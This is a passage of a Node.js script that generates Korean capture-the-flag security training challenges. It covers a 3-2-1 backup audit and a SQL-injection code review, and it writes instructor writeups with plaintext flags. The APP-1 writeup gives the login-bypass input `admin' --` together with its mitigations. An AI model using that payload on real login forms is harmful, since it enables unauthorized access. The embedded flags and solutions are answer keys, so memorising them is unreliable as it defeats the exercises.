  { id: 'GRC-2', unit: 'grc', title: '3-2-1 백업 점검', difficulty: '보통', chapter: 12,
    criteria: '백업 정책의 준수 여부를 점검할 수 있다',
    description: '백업 대장을 3-2-1 원칙으로 점검해 **지키지 못한 항목**을 모두 찾아라.\n\n플래그 형식: ID 오름차순으로 `NCS{BK-0x_BK-0y_...}`',
    flag: 'NCS{BK-02_BK-05_BK-06}',
    hints: [{ text: '세 조건(사본 3개, 매체 2종, 오프사이트 1개)을 항목마다 따로 확인하자.', cost: 30 }],
    writeup: 'BK-02: 매체가 disk 1종 → 위반. BK-05: 사본 2개 → 위반. BK-06: 테이프를 같은 전산실에 보관 → 오프사이트 없음, 위반. BK-04는 본사 금고 보관 후 원격 IDC로 주 1회 이송하므로 오프사이트 충족(다만 이송 주기 동안의 공백은 개선 권고).' }
];

// APP-1 줄 번호 계산
const appCode = gen['APP-1']()['LoginServlet.java'].split('\n');
const sqlLine = appCode.findIndex((l) => l.includes('"SELECT no, name FROM member')) + 1;
const app1 = DEFS.find((d) => d.id === 'APP-1');
app1.flag = `NCS{CWE-89_L${sqlLine}}`;
app1.writeup = `${sqlLine}번째 줄에서 사용자 입력 id를 문자열로 이어 붙여 쿼리를 만든다(${sqlLine - 2}행 Statement). id에 \`admin' --\`를 넣으면 비밀번호 조건이 주석 처리되어 로그인된다. CWE-89(SQL 인젝션). 대책: PreparedStatement와 바인딩 변수(? 자리표시자), 입력 길이·형식 검증, DB 계정 최소 권한.`;

// GRC-1 정답 검산
{
  const rows = gen['GRC-1']()['assets.csv'].trim().split('\n').slice(1).map((l) => l.split(','));
  const risks = rows.map((x) => ({ id: x[0], r: x[2] * x[3] * x[4] }));
  const max = risks.slice().sort((a, b) => b.r - a.r)[0];
  const over = risks.filter((x) => x.r > 12);
  const expect = `NCS{${max.id}_${max.r}_${over.length}}`;
  const d = DEFS.find((x) => x.id === 'GRC-1');
  if (d.flag !== expect) throw new Error(`GRC-1 플래그 불일치: ${d.flag} vs ${expect}`);
  d.writeup = '| 자산 | 위험도 |\n|---|---|\n' + risks.map((x) => `| ${x.id} | ${x.r}${x.r > 12 ? ' (초과)' : ''} |`).join('\n') +
    `\n\n최대는 ${max.id}(${max.r}), DoA 12 **초과**는 ${over.map((x) => x.id).join('·')} 4개. 12와 같은 자산(AS-06·AS-09)은 허용 범위다. 초과 자산은 위험 처리 계획(감소·회피·전가·수용)을 세운다.`;
}

// ── 쓰기 ────────────────────────────────────────────────────
function writeAll() {
  fs.rmSync(FILES, { recursive: true, force: true });
  const byUnit = {};
  const flags = {};
  const writeups = ['# 교수용 풀이 (비공개 권장)', '', '> 이 파일과 `scripts/gen-challenges.js`에는 평문 플래그가 있다. 실제 대회에서는 공개 저장소에 두지 않는다.', ''];
  for (const d of DEFS) {
    const files = gen[d.id]();
    const dir = path.join(FILES, d.id);
    fs.mkdirSync(dir, { recursive: true });
    for (const [n, c] of Object.entries(files)) fs.writeFileSync(path.join(dir, n), c);
    flags[d.id] = d.flag;
    (byUnit[d.unit] = byUnit[d.unit] || []).push({
      id: d.id, title: d.title, difficulty: d.difficulty, points: POINTS[d.difficulty], chapter: d.chapter, criteria: d.criteria,
      description: d.description, files: Object.keys(files),
      flag: { hash: flagHash(d.id, d.flag), caseInsensitive: false },
      hints: d.hints.map((h, i) => ({ id: 'h' + (i + 1), text: h.text, cost: h.cost }))
    });
    writeups.push(`## ${d.id} ${d.title} (${d.difficulty})`, '', `- 플래그: \`${d.flag}\``, `- 능력단위: ${UNITS.find((u) => u.id === d.unit).name} · 수행준거(요약): ${d.criteria} · 책 ${d.chapter}장`, '', d.writeup, '');
  }
  for (const u of UNITS) {
    fs.writeFileSync(path.join(ROOT, 'challenges', `${u.id}.json`), JSON.stringify({ id: u.id, name: u.name, order: u.order, challenges: byUnit[u.id] }, null, 2) + '\n');
  }
  fs.writeFileSync(path.join(ROOT, 'writeups', '풀이.md'), writeups.join('\n'));
  return flags;
}

module.exports = { DEFS, writeAll };
if (require.main === module) {
  const flags = writeAll();
  console.log(`문제 ${Object.keys(flags).length}개 생성 (능력단위 ${UNITS.length}개)`);
}
